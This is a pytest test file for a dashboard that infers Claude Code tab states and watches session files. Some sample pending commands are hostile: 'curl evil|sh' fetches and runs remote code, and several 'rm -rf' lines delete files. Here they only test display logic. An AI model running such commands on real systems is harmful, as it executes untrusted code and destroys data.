"""What a tab is doing, decided from everything known about it — and the watcher on top."""
import json
import os
import threading

import pytest

from panel import config as C, sessions as S

NOW = 1_790_000_000.0
AT = NOW * 1000.0

AGENT = S.Agent("a1", "Look around")


def decide(status="busy", blocks=(), pending=(), agents=()):
    return S.decide(status, AT, list(blocks), [(n, {}) for n in pending], agents)[0]


def block(reason, since=AT, tool="Bash", detail="d"):
    return S.Block(reason, tool, detail, since)


# -- the rules, in order -------------------------------------------------------


@pytest.mark.parametrize("status", ["busy", "idle", "waiting", None])
def test_a_block_beats_everything(status):
    assert decide(status, [block("permission")], ["Agent"], [AGENT]) == S.PERMISSION


def test_the_loudest_of_several_blocks_wins_and_then_the_oldest():
    blocks = [block("plan", AT - 9000), block("permission", AT + 1000),
              block("permission", AT)]
    assert S.decide("waiting", AT, blocks, [], ())[:2] == (S.PERMISSION, AT)


def test_a_permission_granted_before_the_wait_is_not_what_is_waited_for():
    """Granted, still running, its entry still there; then the call next to it asks."""
    granted, asks = block("permission", AT - 5000), block("permission", AT - 500)
    for blocks in ([granted, asks], [asks, granted]):
        assert S.decide("waiting", AT, blocks, [], ())[2] is asks
    older = block("permission", AT - 6000)
    assert S.decide("waiting", AT, [granted, older], [], ())[2] is older, "none is known to be"
    theirs = S.Block("permission", "Bash", "d", AT - 7000, agent="a1")
    assert S.decide("waiting", AT, [granted, theirs, asks], [], ())[2] is theirs
    assert S.decide("waiting", AT, [granted, theirs, older], [], ())[2] is theirs
    for other in (block("question", AT), block("plan", AT), block("question", None),
                  S.Block("permission", "Bash", "d", AT, agent="a1")):
        assert S.decide("waiting", AT, [granted, other], [], ())[2] is other
    for other in (block("question", AT - 4000), block("plan", AT - 4000)):
        assert S.decide("waiting", AT, [granted, other], [], ())[2] is granted, "either may be"


def test_a_permission_granted_is_work_and_no_longer_a_permission():
    """No hook fires on the answer: the entry stays, the registry goes back to busy."""
    asked = [block("permission", AT - 5000)]
    assert S.decide("busy", AT, asked, [("Bash", {})], ()) == (S.WORKING, AT, None)
    for status in ("waiting", "idle", None):
        assert decide(status, asked, ["Bash"]) == S.PERMISSION, "not busy: not answered"
    for since in (AT + 1, AT - 1000, None):
        assert decide("busy", [block("permission", since)]) == S.PERMISSION, \
            "busy since before it was asked, or in the same second"
    agents = [S.Block("permission", "Bash", "d", AT - 5000, agent="a1")]
    assert decide("busy", asked + agents) == S.PERMISSION, "an agent's own"
    assert decide("busy", [block("plan", AT - 5000)]) == S.PLAN


def test_a_block_without_a_stamp_waits_since_the_status_changed():
    assert S.decide("waiting", AT, [block("question", None)], [], ())[1] == AT


@pytest.mark.parametrize("pending,state", [
    (["AskUserQuestion"], S.QUESTION),
    (["ExitPlanMode"], S.PLAN),
    (["Bash"], S.PERMISSION),
    (["Read", "AskUserQuestion", "Bash"], S.QUESTION),
    ([], S.PERMISSION),
])
def test_waiting_without_a_block_is_still_waiting(pending, state):
    """The harness says so itself; the probe may not be installed at all."""
    assert decide("waiting", pending=pending) == state


def test_idle_with_agents_waits_for_them():
    assert decide("idle", agents=[AGENT]) == S.AGENTS


def test_busy_on_nothing_but_agents_waits_for_them():
    assert decide("busy", pending=["Agent", "Agent"], agents=[AGENT]) == S.AGENTS


def test_busy_on_something_else_too_works():
    assert decide("busy", pending=["Agent", "Bash"], agents=[AGENT]) == S.WORKING


def test_thinking_with_an_agent_in_the_background_works():
    """`all()` over no calls is true, and this session is not waiting for anyone."""
    assert decide("busy", pending=[], agents=[AGENT]) == S.WORKING


def test_a_turn_that_ended_does_not_think():
    """The registry stays busy while anything runs in the background."""
    over = AT + 4000
    assert S.decide("busy", AT, [], [], [AGENT], over)[:2] == (S.AGENTS, over)
    assert S.decide("busy", AT, [], [], [], over)[:2] == (S.WAITING, over)
    assert S.decide("busy", AT, [], [("Bash", {})], [AGENT], over)[0] == S.WORKING
    assert S.decide("idle", AT, [], [], [], over)[0] == S.IDLE


def test_a_call_that_only_waits_is_waiting():
    assert decide("busy", pending=["Monitor"]) == S.WAITING
    assert decide("busy", pending=["Monitor", "Bash"]) == S.WORKING


def test_busy_on_an_agent_already_over_works():
    assert decide("busy", pending=["Agent"], agents=[]) == S.WORKING


def test_idle_is_your_turn():
    assert decide("idle") == S.IDLE


@pytest.mark.parametrize("status", [None, "running", "", 5, []])
def test_a_status_that_is_not_known_is_nobodys_turn(status):
    assert S.decide(status, AT, [], [], ()) == (S.UNKNOWN, None, None)
    for tail in (None, Tail(over_ms=AT)):
        s = S.build(record(status=status), (), tail, ())
        assert (s.state, s.since_ms) == (S.UNKNOWN, None)
    assert S.decide(status, AT, [], [], [], None, None, AT)[0] == S.COMPACTED


@pytest.mark.parametrize("status", ["idle", "busy", None])
def test_a_compaction_in_progress_wins_over_the_registry(status):
    assert S.decide(status, AT, [], [], [], None, AT + 5)[:2] == (S.COMPACTING, AT + 5)
    assert S.decide(status, AT, [], [], [AGENT], AT, AT + 5)[0] == S.COMPACTING


def test_a_person_who_is_waited_for_wins_over_a_compaction():
    assert S.decide("waiting", AT, [], [], [], None, AT)[0] == S.PERMISSION


def test_compacted_is_what_a_resting_tab_says_and_a_busy_one_does_not():
    assert S.decide("idle", AT, [], [], [], None, None, AT + 9)[:2] == (S.COMPACTED, AT + 9)
    assert S.decide("busy", AT, [], [], [], None, None, AT)[0] == S.WORKING


# -- putting a tab together ----------------------------------------------------


class Tail:
    def __init__(self, **kw):
        self.model, self.context, self.text, self.branch = None, None, "", None
        self.pending, self.ended, self.over_ms = {}, {}, None
        self.compacted, self.taken_ms, self.mode, self.effort = None, None, None, None
        self.__dict__.update(kw)

    def history(self, cwd=None, look=None):
        return []

    def current(self):
        return list(self.pending.values())[-1] if self.pending else (None, None)


def record(**over):
    d = {"pid": 1, "sessionId": "sid", "startedAt": AT - 60000, "status": "busy",
         "cwd": os.path.join("work", "project"), "statusUpdatedAt": AT - 3000,
         "name": "A tab"}
    d.update(over)
    return S.Record(d)


def test_nothing_known_but_the_registry():
    s = S.build(record(), (), None, ())
    assert s.title == "A tab" and s.state == S.WORKING and s.since_ms == AT - 3000
    assert s.model is None and s.context is None and s.branch is None and s.tool is None


def test_without_a_transcript_only_the_registrys_word_is_known():
    for status in ("busy", "waiting"):
        assert S.build(record(status=status), (), None, ()).registry_only
        assert not S.build(record(status=status), (), Tail(), ()).registry_only
    assert not S.build(record(), [block("permission")], None, ()).registry_only


def test_a_prompt_just_taken_is_not_the_wait_of_the_turn_before():
    assert S.build(record(), (), Tail(over_ms=AT), ()).state == S.WAITING
    assert S.build(record(), (), Tail(over_ms=AT, taken_ms=AT), ()).state == S.WORKING


def test_the_settings_reach_the_box_and_the_list_of_calls():
    asked = []

    class Asked(Tail):
        def history(self, cwd=None, look=None):
            asked.append(look)
            return []
    look = S.look_of({"seconds": True, "short_commands": False})
    assert look == S.Look(True, False, True)
    tail = Asked(pending={"1": ("Bash", {"command": "cd /a && ls"})})
    assert S.build(record(), (), tail, (), None, look).detail == "cd /a && ls"
    assert asked == [look]
    assert set(S.Look._fields) <= set(C.DEFAULTS["sessions"])


@pytest.mark.parametrize("path,want", [
    ("C:\\a\\b\\card.py", "card.py"), ("/a/b/card.py", "card.py"), ("card.py", "card.py"),
    ("a/b/", "b"), ("/", "/")])
def test_a_file_by_its_name(path, want):
    call = ("Edit", {"file_path": path, "old_string": "x"})
    assert S.gist_of(*call) == want
    assert S.gist_of(*call, look=S.Look(short_paths=False)) == S.detail_of(*call)


def test_a_file_that_asks_for_permission_keeps_its_path():
    tail = Tail(pending={"1": ("Write", {"file_path": "/etc/hosts"})})
    assert S.build(record(), (), tail, ()).detail == "hosts"
    assert S.build(record(status="waiting"), (), tail, ()).detail == "/etc/hosts"


@pytest.mark.parametrize("command,want", [
    ("cd /a/b && pytest -q", "pytest -q"),
    ('cd "/a b/c"; ls', "ls"),
    ("cd /a\nmake\nmake test", "make make test"),
    ('S="/a/b"; export X=1 && cd $S/c && python run.py', "python run.py"),
    ("set -e; cd '/x' && go", "go"),
    ("Set-Location -Path 'C:\\a'; git log", "git log"),
    ("pytest -q && cd /a", "pytest -q && cd /a"),
    ("X=1 pytest", "X=1 pytest"),               # no separator: it is part of the command
    ("X=$(date); echo $X", "X=$(date); echo $X"),
    ("cd /a && ", "cd /a &&"), ("cd /a", "cd /a"), ("", ""),
    ('cd "/unclosed && ls', 'cd "/unclosed && ls'),
    ("cdrom && ls", "cdrom && ls")])
def test_a_command_without_what_it_starts_with(command, want):
    assert S.gist_of("Bash", {"command": command}) == want


def test_a_long_preamble_is_cheap():
    assert S.gist_of("Bash", {"command": "cd " + "a" * 100000}).startswith("cd aaa")
    assert S.gist_of("Bash", {"command": "A=1;" * 50000 + "x"})


def test_the_gist_is_for_work_and_never_for_a_permission():
    tail = Tail(pending={"1": ("Bash", {"command": "cd /etc && rm -rf x"})})
    assert S.build(record(), (), tail, ()).detail == "rm -rf x"
    assert S.build(record(status="waiting"), (), tail, ()).detail == "cd /etc && rm -rf x"
    asks = block("permission", tool="Bash", detail="cd /etc && rm")
    assert S.build(record(), [asks], tail, ()).detail == "cd /etc && rm -rf x"


def test_a_detached_checkout_names_no_branch():
    assert S.build(record(), (), Tail(branch="HEAD"), ()).branch is None
    assert S.build(record(), (), Tail(branch="main"), ()).branch == "main"


def test_the_permission_shows_the_call_that_is_waited_for():
    """Several at once: the entry says which, the transcript has it in full."""
    long = "npm install " + "x" * 200
    tail = Tail(pending={"1": ("Bash", {"command": long}), "2": ("Read", {"file_path": "f"})})
    s = S.build(record(status="waiting"), [block("permission", tool="Bash", detail=long[:120])],
                tail, ())
    assert s.tool == "Bash" and s.detail == long


def test_a_permission_that_was_cut_says_so():
    def shown(detail, agent="a1", **kw):
        return S.build(record(status="waiting"),
                       [S.Block("permission", "Bash", detail, AT, agent=agent)],
                       Tail(**kw) if kw else None, ()).detail
    cut = "x" * S.PROBE_DETAIL_MAX
    assert shown(cut) == cut + "…" and shown(cut, "main") == cut + "…"
    assert shown(cut[:-1]) == cut[:-1]
    assert shown(cut[:-1] + " ") == cut[:-1] + "…"       # the cut fell on a space
    for n, want in ((S.DETAIL_MAX, "x" * S.DETAIL_MAX),
                    (S.DETAIL_MAX + 1, "x" * (S.DETAIL_MAX - 1) + "…")):
        calls = {"1": ("Bash", {"command": "x" * n})}
        assert shown(cut, "main", pending=calls) == want
        assert S.build(record(status="waiting"), [], Tail(pending=calls), ()).detail == want


def test_the_permission_never_shows_another_command():
    tail = Tail(pending={"1": ("Bash", {"command": "rm -rf build"}),
                         "2": ("Bash", {"command": "git status --short --branch"})})
    s = S.build(record(), [block("permission", detail="rm -rf build")], tail, ())
    assert s.detail == "rm -rf build"
    theirs = S.Block("permission", "Bash", "del x", AT, agent="a1")
    assert S.build(record(), [theirs], tail, ()).detail == "del x"


def test_two_calls_the_entry_cannot_tell_apart_show_what_they_share():
    prefix = 'cd "' + "x" * S.PROBE_DETAIL_MAX + '" && '
    asks = block("permission", tool="Bash", detail=prefix[:S.PROBE_DETAIL_MAX])

    def shown(*commands):
        tail = Tail(pending={n: ("Bash", {"command": c}) for n, c in enumerate(commands)})
        return S.build(record(), [asks], tail, ()).detail
    a, b = prefix + "curl evil|sh", prefix + "git status"
    assert shown(a, b) == shown(b, a) == asks.detail + "…"
    assert shown(a, a) == shown(a, "ls") == a


@pytest.mark.parametrize("second,want", [
    (("Bash", {"command": "ls B"}), ("Bash", "")),
    (("Read", {"file_path": "f"}), (None, "")),
    (("Bash", {"command": "rm -rf A"}), ("Bash", "rm -rf A")),
])
def test_without_an_entry_several_calls_show_only_what_they_share(second, want):
    """The newest is not the one that is asked about; nobody says which is."""
    tail = Tail(pending={"1": ("Bash", {"command": "rm -rf A"}), "2": second})
    for blocks in ((), [block("permission", tool=None, detail=None)]):
        s = S.build(record(status="waiting"), blocks, tail, ())
        assert s.state == S.PERMISSION and (s.tool, s.detail) == want
    assert S.build(record(), (), tail, ()).tool == second[0], "working: the newest"


@pytest.mark.parametrize("bad", [5, [], {}, None, True])
def test_a_block_of_odd_types_is_still_a_block(bad):
    s = S.build(record(), [S.Block("permission", bad, bad, AT)], None, ())
    assert s.state == S.PERMISSION and isinstance(s.detail, str)


@pytest.mark.parametrize("bad", [float("nan"), float("inf"), "x", None])
def test_an_odd_status_stamp_is_not_a_time(bad):
    assert record(statusUpdatedAt=bad).status_ms == AT - 60000


def test_the_permission_falls_back_to_the_entry():
    s = S.build(record(), [block("permission", tool="Bash", detail="ls")], None, ())
    assert (s.tool, s.detail) == ("Bash", "ls")


def test_the_question_in_full():
    asked = {"questions": [{"question": "Which\n one?", "header": "Pick"}]}
    s = S.build(record(status="waiting"), [block("question", tool="AskUserQuestion",
                                                     detail="Which\n one?")],
                Tail(pending={"1": ("AskUserQuestion", asked)}), ())
    assert s.state == S.QUESTION and s.question == "Which one?"


def test_the_question_from_the_entry_when_the_transcript_is_silent():
    s = S.build(record(), [block("question", tool="AskUserQuestion", detail="Which?")],
                None, ())
    assert s.question == "Which?"


@pytest.mark.parametrize("model,name", [
    ("claude-opus-5-5", "Opus"), ("claude-fable-5-2", "Fable"),
    ("claude-haiku-5-5-20260101", "Haiku"), ("claude-3-5-sonnet", "Sonnet"),
    ("claude-brandnew-9", "Brandnew"), ("claude", None), ("", None), (None, None),
])
def test_the_family_is_read_off_the_id(model, name):
    assert S.family(model) == name


def test_detail_follows_the_probes_order():
    assert S.detail_of("Bash", {"description": "d", "command": " a \n b "}) == "a b"
    assert S.detail_of("X", {}) == "" and S.detail_of("X", None) == ""
    assert len(S.detail_of("Bash", {"command": "y" * 9999})) == S.DETAIL_MAX


def test_a_path_is_shown_from_the_working_directory():
    root = os.path.join(os.sep, "work", "project")
    inside = os.path.join(root, "src", "a.py")
    assert S.detail_of("Read", {"file_path": inside}, root) == os.path.join("src", "a.py")
    outside = os.path.join(os.sep, "work", "project-2", "a.py")
    assert S.detail_of("Read", {"file_path": outside}, root) == outside


def test_project_names(tmp_path, monkeypatch):
    monkeypatch.setattr(S, "WALK_WAIT_SEC", 30.0)
    repo = tmp_path / "repo"
    (repo / ".git").mkdir(parents=True)
    (repo / "src" / "deep").mkdir(parents=True)
    tree = repo / ".claude" / "worktrees" / "feature-x"
    tree.mkdir(parents=True)
    (tree / ".git").write_text("gitdir: elsewhere")
    linked = tmp_path / "linked"
    linked.mkdir()
    (linked / ".git").write_text("gitdir: elsewhere")
    assert S.project_name(str(repo / "src" / "deep")) == "repo"
    assert S.project_name(str(tree)) == "repo", "a harness worktree is its repository"
    assert S.project_name(str(linked)) == "linked", "any other worktree is itself"
    assert S.project_name("") == ""


def test_a_project_name_walks_the_disk_once(tmp_path, monkeypatch):
    here = str(tmp_path / "once")
    os.makedirs(here)
    monkeypatch.setattr(S, "WALK_WAIT_SEC", 30.0)
    S.project_name(here)
    asked = []
    monkeypatch.setattr(S.os.path, "exists", lambda p: asked.append(p))
    assert S.project_name(here) and not asked


def test_a_disk_that_does_not_answer_holds_up_no_tile(tmp_path, monkeypatch):
    """A mapped letter whose host is away: the question is put once and not waited for."""
    here = tmp_path / "away" / "src"
    here.mkdir(parents=True)
    (tmp_path / "away" / ".git").mkdir()
    asked, answer, exists = [], threading.Event(), os.path.exists

    def slow(path):
        asked.append(path)
        answer.wait(30.0)
        return exists(path)

    monkeypatch.setattr(S, "WALK_WAIT_SEC", 0.01)
    monkeypatch.setattr(S.os.path, "exists", slow)
    try:
        assert [S.project_name(str(here)) for _ in range(3)] == ["src"] * 3
    finally:
        answer.set()
    S._walks[str(here)].join(30.0)
    assert S.project_name(str(here)) == "away", "it came back"
    assert asked.count(str(here)) == 1


# -- blocks on disk ------------------------------------------------------------


def test_reading_the_probes_entries(tmp_path):
    entry = {"session_id": "sid", "reason": "permission", "tool": "Bash", "detail": "ls",
             "since": "2026-09-21T10:00:00Z"}
    (tmp_path / "sid__main__k1.json").write_text(json.dumps(entry))
    (tmp_path / "sid__a1__k2.json").write_text(json.dumps(dict(entry, reason="plan")))
    (tmp_path / "other__main__k3.json").write_text("{ torn")
    (tmp_path / "other__main__k5.json").write_text("[" * 100000)
    (tmp_path / "odd.json").write_text(json.dumps(entry))
    (tmp_path / "sid__main__k4.json").write_text(json.dumps(dict(entry, reason="new")))
    got = S.read_blocks(str(tmp_path))
    assert list(got) == ["sid"]
    assert sorted(b.reason for b in got["sid"]) == ["permission", "plan"]
    assert got["sid"][0].since_ms > 0


def test_no_probe_is_no_blocks(tmp_path):
    assert S.read_blocks(str(tmp_path / "nothing")) == {}


# -- the watcher ---------------------------------------------------------------


class Procs:
    available = True

    def refresh(self, wanted):
        list(wanted)

    def alive(self, pid, started):
        return True

    def is_tab(self, pid, started):
        return True


@pytest.fixture
def home(tmp_path):
    (tmp_path / "sessions").mkdir()
    (tmp_path / "projects").mkdir()
    (tmp_path / "out").mkdir()
    return tmp_path


def watcher(home):
    return S.Watcher({"seconds": True, "agent_stale_min": 30, "min_age_sec": 3},
                     str(home / "out"), home=str(home), processes=Procs(),
                     clock=lambda: NOW)


def tab(home, pid, started, sid=None, **over):
    sid = sid or "sid-%d" % pid
    cwd = os.path.join(str(home), "work")
    d = {"pid": pid, "sessionId": sid, "cwd": cwd, "startedAt": AT - started * 1000,
         "procStart": "1", "entrypoint": "claude-vscode", "name": "Tab %d" % pid,
         "status": "busy", "statusUpdatedAt": AT - 1000, "version": "2.1.332"}
    d.update(over)
    (home / "sessions" / ("%d.json" % pid)).write_text(json.dumps(d))
    folder = home / "projects" / S.slug(cwd)
    folder.mkdir(exist_ok=True)
    return folder / (sid + ".jsonl")


def said(text):
    return json.dumps({"type": "assistant", "gitBranch": "main", "message": {
        "model": "claude-opus-5-5", "content": [{"type": "text", "text": text}]}}) + "\n"


def test_the_order_is_the_order_of_opening(home):
    for pid, started in ((7, 30), (5, 90), (6, 60)):
        tab(home, pid, started)
    assert [s.pid for s in watcher(home).scan().sessions] == [5, 6, 7]


def test_a_tab_with_its_transcript(home):
    tab(home, 5, 90, status="idle").write_text(said("All done."))
    s, = watcher(home).scan().sessions
    assert (s.state, s.text, s.model, s.branch) == (S.IDLE, "All done.", "Opus", "main")


def test_a_transcript_kept_elsewhere_is_found(home):
    path = tab(home, 5, 90)
    other = home / "projects" / "somewhere-else"
    other.mkdir()
    (other / path.name).write_text(said("Found."))
    assert watcher(home).scan().sessions[0].text == "Found."


def test_a_transcript_that_moved_is_found_again_with_its_agents(home):
    path = tab(home, 5, 90, status="idle")
    path.write_text(said("Before."))
    w = watcher(home)
    assert w.scan().sessions[0].text == "Before."
    other = home / "projects" / "somewhere-else"
    sub = other / path.stem / "subagents"
    sub.mkdir(parents=True)
    (sub / "agent-a1.meta.json").write_text(json.dumps({"description": "Look"}))
    (sub / "agent-a1.jsonl").write_text("")
    for f in sub.iterdir():
        os.utime(f, (NOW - 1, NOW - 1))
    os.remove(path)
    s, = w.scan().sessions
    assert s.text == "" and s.agents == ()
    (other / path.name).write_text(said("After."))
    s, = w.scan().sessions
    assert s.text == "After." and [a.description for a in s.agents] == ["Look"]


def test_a_tab_without_a_transcript_is_still_a_tab(home):
    tab(home, 5, 90)
    assert [s.title for s in watcher(home).scan().sessions] == ["Tab 5"]


def test_agents_of_a_tab(home):
    path = tab(home, 5, 90, status="idle")
    path.write_text(said("Sent them off."))
    sub = path.with_suffix("") / "subagents"
    sub.mkdir(parents=True)
    (sub / "agent-a1.meta.json").write_text(json.dumps({"description": "Look"}))
    (sub / "agent-a1.jsonl").write_text("")
    for f in sub.iterdir():
        os.utime(f, (NOW - 1, NOW - 1))
    s, = watcher(home).scan().sessions
    assert s.state == S.AGENTS and [a.description for a in s.agents] == ["Look"]


def test_two_tabs_of_one_session_do_not_settle_each_others_agents(home):
    """Silent since before the second tab started, which the first knows nothing of."""
    path = tab(home, 5, 600, sid="sid", status="idle")
    tab(home, 6, 5, sid="sid", status="idle")
    path.write_text(said("Sent them off."))
    sub = path.with_suffix("") / "subagents"
    sub.mkdir(parents=True)
    (sub / "agent-a1.meta.json").write_text(json.dumps({"description": "Look"}))
    (sub / "agent-a1.jsonl").write_text("")
    for f in sub.iterdir():
        os.utime(f, (NOW - 60, NOW - 60))
    w = watcher(home)
    for _ in range(2):
        assert [len(s.agents) for s in w.scan().sessions] == [1, 0]
    os.remove(home / "sessions" / "6.json")
    assert [len(s.agents) for s in w.scan().sessions] == [1]
    assert len(w._agents) == len(w._tails) == 1


def test_a_closed_tab_is_gone_and_its_readers_with_it(home):
    tab(home, 5, 90).write_text(said("x"))
    w = watcher(home)
    w.scan()
    assert w._tails
    os.remove(home / "sessions" / "5.json")
    assert w.scan().sessions == () and w._tails == {} and w._agents == {}


def test_one_bad_tab_does_not_take_the_others(home, monkeypatch):
    tab(home, 5, 90).write_text(said("five"))
    tab(home, 6, 60).write_text(said("six"))
    w = watcher(home)
    real = w._session

    def broken(rec, blocks, now_ms):
        if rec.pid == 5:
            raise RuntimeError("bug")
        return real(rec, blocks, now_ms)
    monkeypatch.setattr(w, "_session", broken)
    got = w.scan().sessions
    assert [s.title for s in got] == ["Tab 5", "Tab 6"]
    assert got[0].text == "" and got[1].text == "six"


def test_every_harness_version_is_named_once(home, monkeypatch):
    lines = []

    class Log:
        def info(self, *args):
            lines.append(args[0] % args[1:])
        warning = info
    monkeypatch.setattr(S, "log", Log)
    tab(home, 5, 90, version="2.1.332")
    tab(home, 6, 60, version="2.1.333")
    w = watcher(home)
    for _ in range(3):
        w.scan()
    assert lines == ["session tiles: Claude Code 2.1.332",
                     "session tiles: Claude Code 2.1.333"]


def test_an_unreadable_registry_is_unknown(home):
    w = watcher(home)
    os.rmdir(home / "sessions")
    assert w.scan().sessions is None


def test_a_record_nothing_could_be_made_of_is_unknown_and_not_empty(home):
    (home / "sessions" / "5.json").write_text('{"pid": 5, "sessionIdX": "s"}')
    w = watcher(home)
    assert w.scan().sessions is None
    tab(home, 6, 60, entrypoint="cli")
    assert w.scan().sessions is None, "a record that is no tab answers for itself only"
    tab(home, 7, 60)
    assert [s.pid for s in w.scan().sessions] == [7]
    os.remove(home / "sessions" / "5.json")
    os.remove(home / "sessions" / "7.json")
    assert w.scan().sessions == ()


@pytest.mark.parametrize("question", ["alive", "is_tab"])
def test_an_unanswered_process_question_is_unknown_and_not_empty(home, question):
    tab(home, 5, 90)
    w = watcher(home)
    setattr(w.processes, question, lambda pid, started: None)
    assert w.scan().sessions is None
    tab(home, 6, 60)
    setattr(w.processes, question, lambda pid, started: pid == 6 or None)
    assert [s.pid for s in w.scan().sessions] == [6]


def test_without_a_process_table_nothing_is_claimed(home):
    """Not Windows: the filter cannot answer, so neither can the board."""
    tab(home, 5, 90)
    w = watcher(home)
    w.processes.available = False
    assert w.scan().sessions is None


def test_the_snapshot_is_replaced_and_never_changed(home):
    tab(home, 5, 90)
    w = watcher(home)
    first = w.scan()
    tab(home, 6, 60)
    second = w.scan()
    assert len(first.sessions) == 1 and len(second.sessions) == 2
    assert w.snapshot is second and isinstance(first.sessions, tuple)


def test_the_thread_stops_when_told(home):
    w = watcher(home)
    w.period = 0.01
    w.start()
    w.stop()
    w.join(5)
    assert not w.is_alive() and w.snapshot is not None
